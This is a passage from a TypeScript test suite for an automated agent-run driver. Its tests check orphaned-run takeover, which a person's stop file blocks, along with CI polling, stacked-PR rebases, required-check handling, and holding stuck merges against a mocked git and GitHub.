      const { w, owner } = orphaned(on, more)
      await opened($)
      await pass(w, 9.5 * MIN)
      expect(owner()).toBe('gone-owner')
      await pass(w, 1.5 * MIN)
      expect(owner()).toBe('me')
    })
  }

  test('an owner that is opened again, or wakes, before anyone took its run keeps it (1.95.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { w, took, owner } = orphaned(on)
    await opened($)
    await pass(w, 2.5 * MIN)
    w.processes[300] = '300 9'
    for (let i = 0; i < 30; i++) {
      w.store.set('beat:/repo', { sessionId: 'gone-owner', at: w.clock.now(), process: 'p3', pid: '300 9' })
      await w.clock.advance(TICK)
    }
    expect(owner()).toBe('gone-owner')
    expect(took()).toBe(0)
  })

  test('a host that slept takes nothing on waking: the owner has a tick of its own first (1.95.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { w, owner } = orphaned(on, { beatAt: -60 * MIN, owner: '200 7' })
    await opened($)
    await pass(w, MIN)
    w.store.set('beat:/repo', { sessionId: 'gone-owner', at: w.clock.now(), process: 'p0', pid: '200 7' })
    await pass(w, 2 * MIN)
    expect(owner()).toBe('gone-owner')
  })

  test('of two sessions one gets the run: a claim made while this one looked is left alone (1.95.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const { w, took, owner } = orphaned(on)
    w.whileLooking = () => w.store.set('auto:/repo', { ...(w.store.get('auto:/repo') as object), sessionId: 'rival', beatAt: w.clock.now() })
    await opened($)
    await pass(w, 4 * MIN)
    await w.clock.advance(5_000)
    expect(owner()).toBe('rival')
    expect(took()).toBe(0)
  })

  test('a run quiet for more than 12 h is only reported, not taken', async ($, on) => {
    const other = { on: true, phase: 'plan', root: '/repo', sessionId: 'old-owner', hint: '', round: 1, startedAt: 0, beatAt: -13 * 60 * MIN, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 0, finished: 0, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false }
    const w = world(on, { 'auto:/repo': other })
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 8; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('took the run over'))).toBe(false)
    expect(w.notifies.some(n => n.includes('went quiet'))).toBe(true)
    expect(w.prompts).toEqual([])
  })

  test('taking a run over keeps its deploy brake and time cap, skipping only the dead gap', async ($, on) => {
    const other = { on: true, phase: 'run', root: '/repo', sessionId: 'gone-owner', hint: '', round: 1, startedAt: -60 * MIN, beatAt: -20 * MIN, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 1, finished: 1, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false, deployFails: 2, holdStreak: 1 }
    const w = world(on, { 'auto:/repo': other })
    w.files.set(GOALS, QUEUE)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    await w.clock.advance(5_000)
    expect(w.notifies.some(n => n.includes('took the run over'))).toBe(true)
    const status = (await cmd($, 'status')).text ?? ''
    expect(status).toContain('auto-claude on')
    expect(JSON.parse(w.files.get('/repo/.claude/auto-claude.on') ?? '{}')).toMatchObject({ on: true, phase: 'run' })
  })

  test('a stop file the person left keeps an orphaned run reported, not taken; once it is gone the run is taken', async ($, on) => {
    const other = { on: true, phase: 'run', root: '/repo', sessionId: 'gone-owner', hint: '', round: 1, startedAt: 0, beatAt: -20 * MIN, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 1, finished: 1, worktrees: {}, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false }
    const w = world(on, { 'auto:/repo': other })
    w.files.set(GOALS, QUEUE)
    w.files.set('/repo/.claude/auto-claude.stop', '')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('took the run over'))).toBe(false)
    expect(w.notifies.some(n => n.includes('went quiet'))).toBe(true)
    w.files.delete('/repo/.claude/auto-claude.stop')
    await w.clock.advance(TICK)
    await w.clock.advance(5_000)
    expect(w.notifies.some(n => n.includes('took the run over'))).toBe(true)
  })

  test('status names an orphaned owner and how long ago it last ticked', async ($, on) => {
    const other = { on: true, phase: 'run', root: '/repo', sessionId: 'gone-session', hint: '', round: 1, startedAt: 0, beatAt: 1_000 - 25 * MIN, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 0, started: 1, finished: 1, worktrees: {}, ships: [], fixes: {}, merges: 1, held: 0, queueEmpty: false }
    world(on, { 'auto:/repo': other })
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    const text = (await cmd($, 'status')).text ?? ''
    expect(text).toContain('stalled: orphaned')
    expect(text).toContain('gone-ses')
    expect(text).toContain('25 min ago')
  })

  test('status names planning still waiting and what the plan files lack', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    expect((await cmd($, 'status')).text).not.toContain('stalled:')
    w.files.set('/repo/.claude/auto-plan.md', PLAN.replace(/Deploy:.*\n/, ''))
    await w.clock.advance(16 * MIN)
    const text = (await cmd($, 'status')).text ?? ''
    expect(text).toContain('stalled: planning still waiting')
    expect(text).toContain('goals.md is missing')
    expect(text).toContain('no "Deploy:')
  })

  test('a reload while the session sits in a removed worktree keeps ticking the run', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    const beat = () => (JSON.parse(w.files.get('/repo/.claude/auto-claude.on') ?? '{}') as { at?: number }).at ?? 0
    w.gone.add('/repo/worktrees/goal-01-landed')
    await $.session.start({ cwd: '/repo/worktrees/goal-01-landed', surface: 'terminal', isInteractive: true })
    const before = beat()
    await w.clock.advance(TICK)
    expect(beat()).toBeGreaterThan(before)
  })

  test('start from a session whose directory was a removed worktree finds the repository above it', async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    w.cwd = '/repo/worktrees/goal-03-landed'
    w.gone.add('/repo/worktrees/goal-03-landed')
    const text = (await cmd($, 'start')).text ?? ''
    expect(text).toContain('auto-claude on in /repo')
    expect(text).toContain('/repo/worktrees/goal-03-landed no longer exists')
  })

  test('session.start draws the piece even with no run; session.end clears it by the ending id', async ($, on) => {
    const w = world(on)
    on('session.end', (_, e) => ({ sessionId: e.sessionId }))
    const PIECE = '/home/.claude/statusline/me/auto-claude.txt'
    w.files.set(PIECE, 'auto·R1·M2/7')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect(w.files.get(PIECE)).toBe('')
    await cmd($, 'start')
    expect(w.files.get(PIECE)).toMatch(/^auto·\w+ 0m·R1·plan$/)
    await $.session.end({ reason: 'clear', sessionId: 'me', resume: { id: 'me' } })
    expect(w.files.get(PIECE)).toBe('')
  })

  test('a run from goal-mode\'s loop takes its open milestone over from the log; seq starts above the branches there are', async ($, on) => {
    const rec = { on: true, phase: 'run', root: '/repo', sessionId: 'me', hint: '', round: 1, startedAt: 0, remote: 'origin', defaultBranch: 'main', ciMode: 'local', logOffset: 1, started: 1, finished: 0, credit: true, worktrees: { 'goal/07-add': '/repo/worktrees/goal-07-add' }, ships: [], fixes: {}, merges: 0, held: 0, queueEmpty: false }
    const w = world(on, { 'auto:/repo': rec })
    w.files.set(GOALS, QUEUE)
    w.files.set(LOG, `${JSON.stringify({ ts: 'a', event: 'start', goal: 'add() returns a+b', worktree: '/repo/worktrees/goal-07-add', branch: 'goal/07-add' })}\n`)
    w.branches = 'goal/07-add\n'
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await w.clock.advance(1_200)
    expect(w.prompts.at(-1)).toContain('auto-claude 1.0 took the loop over from goal-mode')
    expect(w.prompts.at(-1)).toContain('/repo/worktrees/goal-07-add')
    // Met here: it ships, and the next milestone takes a seq above goal/07.
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.pushes.some(p => p.includes('HEAD:main'))).toBe(true)
    expect(w.adds.at(-1)).toContain('-b goal/08-sub-returns-a-b')
  })
})

describe('a run, local CI, empty branch (1.19.4)', () => {
  test('empty branch lands without a PR: with local CI the milestone is done with no push to main and no deploy', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.emptyBranch = true
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.runs.some(r => r.includes('HEAD:main'))).toBe(false)
    expect(deployRuns(w)).toEqual([])
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b/)
  })
})

describe('a run, github CI', () => {
  test('a met milestone with green CI reaches its successor\'s start in one tick; a pending CI is looked at every 10 s', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    expect(w.adds).toHaveLength(2)
    for (const call of w.runs.filter(a => /^gh pr (create|checks|view|merge)/.test(a))) expect(call).toContain('--repo o/r')

    w.checks = '[{"bucket":"pending"}]'
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    const looks = w.ciLooks
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(10_000)
    expect(w.ciLooks).toBe(looks + 1)
    expect(w.merged).toHaveLength(2)
  })

  test('empty branch lands without a PR: a met milestone whose branch adds no commits over main is done with no gh pr create, no merge and no deploy (1.19.4)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.emptyBranch = true
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.runs.some(a => a.startsWith('gh pr create'))).toBe(false)
    expect(w.merged).toEqual([])
    expect(deployRuns(w)).toEqual([])
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b/)
    expect(w.notifies.some(n => n.includes('merged with no change (already met on main, no PR opened): add() returns a+b'))).toBe(true)
    // The run went on to the next milestone, which is built as usual.
    expect(w.adds).toHaveLength(2)
    // A branch that does add commits still gets its PR (the mock's default rev-list answer is empty output).
    w.emptyBranch = false
    await meet($, w)
    expect(w.runs.some(a => a.startsWith('gh pr create'))).toBe(true)
    expect(w.merged).toHaveLength(1)
  })

  test('the session keeps building while a PR waits on CI: the next milestone is stacked on its branch, then rebased off it and shipped once it lands', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    // Milestone 2 started at once, on milestone 1's branch, with the commit it builds on kept.
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} ${BR1}`)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    // Met while milestone 1 still waits: it waits its turn, unpushed.
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.pushes.some(p => p.includes(BR2))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('- waiting on PR #7: sub() returns a-b')
    // Milestone 1 lands; milestone 2 drops its commits, then is pushed and landed the same way.
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(10_000)
    expect(w.merged).toHaveLength(2)
    expect(w.rebases).toContain(`git -C ${WT2} rebase --onto origin/main tip-of-${BR1}`)
    // Rebased after the session may have pushed it: pushed with a lease.
    expect(w.pushes.find(p => p.includes(`${BR2}:${BR2}`))).toContain('--force-with-lease')
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed after 1 round(s). 2 merged, 0 held')
  })

  test('a pending CI is looked at every 10 s for half an hour, then at every poll (1.85.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    const looks = async (min: number) => {
      const before = w.ciLooks
      await w.clock.advance(min * MIN)
      return (w.ciLooks - before) / min
    }
    expect(await looks(5)).toBeGreaterThanOrEqual(6)
    await w.clock.advance(27 * MIN)
    const later = await looks(10)
    expect(later).toBeGreaterThanOrEqual(1.9)
    expect(later).toBeLessThanOrEqual(2.1)
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(2 * TICK)
    expect(w.merged).toHaveLength(1)
  })

  // Milestone 2 built on milestone 1's branch, whose files the default branch changed too by the time 1 lands.
  async function landsParent($: Engine, w: W, mergeTree: [string, number]) {
    const id = (c: string) => c.repeat(40)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    await meet($, w)
    w.rebaseFails = true
    w.gitSays = [
      [`-C ${WT2} rev-parse --verify origin/main^{commit}`, id('a')],
      [`-C ${WT2} rev-parse --verify HEAD^{commit}`, id('b')],
      [`commit-tree ${id('a')}^{tree}`, id('d')],
      ['merge-tree', ...mergeTree],
      ['rev-list --count --merges', '1'],
      [`commit-tree ${id('e')}`, id('f')],
    ]
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    return id
  }

  test('a stacked milestone whose rebase fails lands by the merge that knows its parent landed, with no fix goal (1.86.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const id = await landsParent($, w, ['e'.repeat(40), 0])
    expect(w.runs).toContain(`git -C ${WT2} reset --keep ${id('f')}`)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(2)
    expect(w.pushes.find(p => p.includes(`${BR2}:${BR2}`))).toContain('--force-with-lease')
    expect(parseQueue(w.files.get(GOALS) ?? '').some(i => i.base !== undefined)).toBe(false)
  })

  test('a stacked milestone in a real conflict gets a fix goal that names the merge to settle and the files (1.86.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    const id = await landsParent($, w, [`${'e'.repeat(40)}\ncalc.py`, 1])
    expect(w.merged).toHaveLength(1)
    const fix = parseQueue(w.files.get(GOALS) ?? '').find(i => i.base !== undefined)
    expect(fix?.base).toBe(BR2)
    expect(fix?.condition).toContain(`run git merge ${id('d').slice(0, 12)} and settle the conflicts`)
    expect(fix?.condition).toContain('calc.py')
    expect(w.runs.some(a => a.startsWith(`git -C ${WT2} reset`))).toBe(false)
  })

  test('a stacked milestone that conflicts once its parent lands gets a fix goal that merges it by hand', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    await meet($, w)
    w.rebaseFails = true
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
    expect(w.rebases).toHaveLength(0)
    const fix = parseQueue(w.files.get(GOALS) ?? '').find(i => i.base !== undefined)
    expect(fix?.base).toBe(BR2)
    expect(fix?.condition).toContain(`run git merge ${'c'.repeat(12)} and settle the conflicts`)
    // The fix goal is built next, on milestone 2's branch.
    expect(w.adds.at(-1)).toContain(`-b goal/03-`)
    expect(w.adds.at(-1)).toMatch(new RegExp(`${BR2}$`))
  })

  test('a broken deploy is repaired before a stacked milestone merges on top of it', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    // Milestone 2 is built and stacked while milestone 1 waits on CI.
    await meet($, w)
    w.deployExit = 1
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(10_000)
    // Milestone 1 landed, its deploy failed: milestone 2 stays stacked, the repair is built from main.
    expect(w.merged).toHaveLength(1)
    expect(deployRuns(w).filter(r => r.includes('deploy.sh'))).toHaveLength(1)
    expect((await cmd($, 'status')).text).toContain('- waiting on the milestone ahead of it: sub() returns a-b')
    expect(w.adds.at(-1)).toMatch(/origin\/main$/)
    expect(w.prompts.at(-1)).toMatch(/deploy/i)
    // The repair lands first and deploys; only then does milestone 2 go.
    w.deployExit = 0
    await meet($, w)
    expect(w.merged).toHaveLength(3)
    const order = w.pushes.filter(p => p.includes(' push -u ')).map(p => p.split(' ').find(t => t.includes(':goal/'))?.split(':')[1])
    expect(order.indexOf(BR2)).toBeGreaterThan(order.findIndex(b => b?.startsWith('goal/03-')))
    expect((await cmd($, 'status')).text).toContain('3 merged, 0 held')
  })

  test('a shipping error is not held before the model was asked: the question waits while it builds another milestone', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.gitGone = true
    await planned($, w)
    await meet($, w)
    // Milestone 2 is built for 20 min while milestone 1's push keeps failing.
    await turnStart($)
    for (let i = 0; i < 40; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(false)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(0)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(1)
    // It gets 10 min to act before the hold.
    for (let i = 0; i < 16; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(false)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(true)
  })

  // de-artifact PR #646, 2026-12-15 (~/.cache/auto-claude/problems-20261215/): one diff judge (10:11:45Z), so
  // one merge was tried and refused ("the base branch policy prohibits the merge"); CI then ran again on the
  // pushed head, and each 10 s look that found it pending carried the refusal's note on, counted as the same
  // error, so the line was asked about and held at 10:26:52Z (HOLD_MIN_MS after the refusal) as "the same
  // error 102 checks in a row". Measured on de-artifact #648 (2026-12-16): `gh pr checks --required` lists only
  // the required checks already created on the head; its main-merge-gate ruleset also requires test (windows),
  // test (macos), au-qc and clap-host-sim, which start later, which is how the listing read green at all.
  const POLICY = 'GraphQL: Pull request is not mergeable: the base branch policy prohibits the merge. (mergePullRequest)'
  const ruleset = (names: string[]) => JSON.stringify([{ type: 'deletion' }, { type: 'required_status_checks', parameters: { required_status_checks: names.map(context => ({ context })) } }])
  const run_ = (name: string, status = 'COMPLETED', conclusion = 'SUCCESS') => ({ __typename: 'CheckRun', name, status, conclusion })
  const verifies = (w: W) => w.runs.filter(a => a.includes('worktree add --detach /repo/worktrees/auto-verify')).length
  const mergeTries = (w: W) => w.runs.filter(a => a.startsWith('gh pr merge 7')).length
  async function requiredNotStarted($: Engine, w: W) {
    w.github = true
    // The listing shows only the required checks created so far, all green.
    w.required = '[{"bucket":"pass"},{"bucket":"pass"}]'
    w.rules = ruleset(['rustfmt', 'test', 'test (windows)'])
    w.rollup = [run_('rustfmt'), run_('test')]
    w.mergeRefused = true
    w.refusal = POLICY
    await planned($, w)
    await meet($, w)
    // Milestone 2 is built meanwhile and met: the session is free to be asked.
    await turnStart($)
    await meet($, w)
  }

  test('de-artifact #646 as logged: one refused merge, then CI pending for 35 min, is not asked about or held, and lands once CI is green (1.61.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.required = '[{"bucket":"pass"}]'
    // Nothing the driver can read says a check is missing or running when it tries.
    w.rules = '[]'
    w.rollup = [run_('rustfmt')]
    w.mergeRefused = true
    w.refusal = POLICY
    // Right after the refused merge, CI runs again on the head (#646's second push).
    w.midRun = { match: 'gh pr merge', go: () => { w.required = '[{"bucket":"pending"}]' } }
    await planned($, w)
    await meet($, w)
    await turnStart($)
    await meet($, w)
    expect(mergeTries(w)).toBe(1)
    for (let i = 0; i < 70; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(0)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
    expect(mergeTries(w)).toBe(1)
    const first = () => w.runs.filter(a => a.includes('worktree add --detach /repo/worktrees/auto-verify origin/goal/01-')).length
    expect(first()).toBe(1)
    // CI finishes green and GitHub lets it merge: milestone 1's head is judged once more and lands.
    w.required = '[{"bucket":"pass"}]'
    w.mergeRefused = false
    await w.clock.advance(TICK)
    expect(w.merged[0]).toContain('gh pr merge 7')
    expect(first()).toBe(2)
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b/)
  })

  test('a required check the --required listing does not show yet is CI not done: de-artifact #646 is waited for, not judged, tried, asked about or held (1.61.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await requiredNotStarted($, w)
    // 35 min: past DIAGNOSE_AT, HOLD_AT and HOLD_MIN_MS.
    for (let i = 0; i < 70; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(0)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(false)
    expect(w.files.get(LOG) ?? '').not.toContain('"event":"held"')
    expect(mergeTries(w)).toBe(0)
    expect(verifies(w)).toBe(0)
    // The rulesets are read once per 10 min, not every tick.
    expect(w.runs.filter(a => a.startsWith('gh api repos/o/r/rules/branches/main')).length).toBeLessThanOrEqual(5)
    expect((await cmd($, 'status')).text).toContain('PR #7')
  })

  test('a PR waiting on required checks lands once they finish, and the wait is logged and told once (1.61.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await requiredNotStarted($, w)
    for (let i = 0; i < 10; i++) await w.clock.advance(TICK)
    const log = (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"merge-waits"'))
    expect(log).toHaveLength(1)
    expect(log[0]).toContain('test (windows)')
    expect(w.notifies.filter(n => n.includes('PR #7 waits for 1 check(s) not done yet (test (windows))'))).toHaveLength(1)
    // The check starts: still not done.
    w.rollup = [run_('rustfmt'), run_('test'), run_('test (windows)', 'IN_PROGRESS', '')]
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(mergeTries(w)).toBe(0)
    // It finishes; GitHub lets it merge.
    w.rollup = [run_('rustfmt'), run_('test'), run_('test (windows)')]
    w.mergeRefused = false
    await w.clock.advance(TICK)
    expect(w.merged[0]).toContain('gh pr merge 7')
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b/)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
  })

  test('a merge refused with no check still running or missing is asked about and held as before (1.61.0)', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await requiredNotStarted($, w)
    // A required review, not a check: every required check is there and finished.
    w.rollup = [run_('rustfmt'), run_('test'), run_('test (windows)')]
    w.refusal = 'GraphQL: Pull request is not mergeable: review required'
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(1)
    for (let i = 0; i < 40; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(true)
    expect(w.merged).toHaveLength(0)
  })

  test('a merge GitHub refuses while a check runs waits without judging the same head again; a new head is judged again (1.61.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.required = '[{"bucket":"pass"}]'
    // No ruleset the driver can read: only the refusal tells it.
    w.rules = '[]'
    w.rollup = [run_('rustfmt'), run_('lint', 'IN_PROGRESS', '')]
    w.mergeRefused = true
    w.refusal = POLICY
    await planned($, w)
    await meet($, w)
    await turnStart($)
    await meet($, w)
    for (let i = 0; i < 40; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))).toHaveLength(0)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
    expect(verifies(w)).toBe(1)
    expect(mergeTries(w)).toBe(1)
    expect(w.notifies.filter(n => n.includes('PR #7 waits for 1 check(s) not done yet (lint); GitHub refused the merge until they finish'))).toHaveLength(1)
    // A new head is pushed to the PR: it is judged before any merge.
    w.prHead = 'moved123456'
    await w.clock.advance(TICK)
    expect(verifies(w)).toBe(2)
    expect(w.merged).toHaveLength(0)
  })

  test('only required checks decide: a red check that is not required does not block the merge (P1)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.required = '[{"bucket":"pass"}]'
    w.checks = '[{"bucket":"pass"},{"bucket":"fail"}]'
    await planned($, w)
    await meet($, w)
    expect(w.runs.some(r => r.startsWith('gh pr checks 7 --repo o/r --required'))).toBe(true)
    expect(w.merged).toHaveLength(1)
    expect(parseQueue(w.files.get(GOALS) ?? '').some(i => i.base !== undefined)).toBe(false)
  })

  test('with no required checks every check decides, and a red one becomes a fix goal (P1)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pass"},{"bucket":"fail"}]'
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    expect(parseQueue(w.files.get(GOALS) ?? '').find(i => i.base !== undefined)?.condition).toContain('CI failed')
  })

  // GitHub after a push (1.88.0): for some seconds it answers for the head before. Here the
  // branch's tip is `tip-of-<branch>`, and w.oid is the head GitHub shows.
  const FIX1 = /The cause of PR #7's failure/g
  const fixesIn = (w: W) => (w.files.get(GOALS) ?? '').match(FIX1)?.length ?? 0
  const TIP1 = `tip-of-${BR1}`
  async function opened($: Engine, w: W, oid: string) {
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    w.oid = oid
    w.prHead = oid
    await planned($, w)
    await meet($, w)
  }
  const mergedAt = (w: W) => w.merged.map(m => /--match-head-commit (\S+)/.exec(m)?.[1])
  const shipOf = (w: W) => (w.store.get('auto:/repo') as { ships: Array<{ state: string; red: number; note?: string; headSeen?: string }> }).ships[0]!

  test('red checks and a conflict of the head before the push are not read as the new one\'s (intrect #2427, 1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.conflict = true
    await opened($, w, 'the-head-before')
    w.prHead = TIP1
    w.checks = '[{"bucket":"fail"}]'
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    w.checks = '[{"bucket":"pass"}]'
    for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
    expect(fixesIn(w)).toBe(0)
    expect(w.merged).toEqual([])
    // GitHub shows the new head: its own checks count, red ones too.
    w.oid = TIP1
    w.conflict = false
    w.checks = '[{"bucket":"fail"}]'
    await w.clock.advance(TICK)
    expect(fixesIn(w)).toBe(1)
    expect(shipOf(w)).toMatchObject({ state: 'fixing', red: 1 })
  })

  test('a head is merged once its workflow runs are done, and only that head (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.runList = '[{"databaseId":5,"status":"in_progress","workflowName":"CI"}]'
    await opened($, w, TIP1)
    w.checks = '[{"bucket":"pass"}]'
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.merged).toEqual([])
    expect(w.notifies.filter(n => n.includes('PR #7 waits for 1 workflow run(s) not done yet (CI)'))).toHaveLength(1)
    w.runList = '[{"databaseId":5,"status":"completed","workflowName":"CI"}]'
    await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual([TIP1])
    expect(w.runs.some(r => r.startsWith(`gh run list --repo o/r --commit ${TIP1} `))).toBe(true)
  })

  test('a head someone else pushed on top is judged and merged as the PR\'s (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.ancestors = [`${TIP1} theirs`]
    await opened($, w, 'theirs')
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual(['theirs'])
  })

  test('a head that moves after its checks were asked for is looked at anew (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.ancestors = [`${TIP1} theirs`]
    await opened($, w, TIP1)
    expect(shipOf(w).headSeen).toBe(TIP1)
    w.checks = '[{"bucket":"fail"}]'
    w.prHead = 'theirs'
    await w.clock.advance(TICK)
    expect(fixesIn(w)).toBe(0)
    w.oid = 'theirs'
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual(['theirs'])
  })

  test('a merge refused because the head moved is looked at anew, not counted as an error (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await opened($, w, TIP1)
    w.mergeRefused = true
    w.refusal = 'GraphQL: Head branch was modified. Review and try the merge again. (mergePullRequest)'
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    expect(shipOf(w).note).toBeUndefined()
    w.mergeRefused = false
    await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual([TIP1])
  })

  test('a PR that shows another head for 10 min is judged as before: nothing waits for good (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await opened($, w, 'forced-over')
    w.checks = '[{"bucket":"pass"}]'
    for (let i = 0; i < 10; i++) await w.clock.advance(TICK)
    expect(w.merged).toEqual([])
    for (let i = 0; i < 14; i++) await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual(['forced-over'])
  })

  test('when GitHub does not say which runs there are, a green head lands after 5 min (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.runListFails = true
    await opened($, w, TIP1)
    w.checks = '[{"bucket":"pass"}]'
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.merged).toEqual([])
    for (let i = 0; i < 8; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })

  test('with every required check green, a run no runner takes is cancelled after 30 min and the milestone lands; it is never held for it (1.88.0)', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.runList = '[{"databaseId":9,"status":"queued","workflowName":"Windows"}]'
    w.required = '[{"bucket":"pending"}]'
    await opened($, w, TIP1)
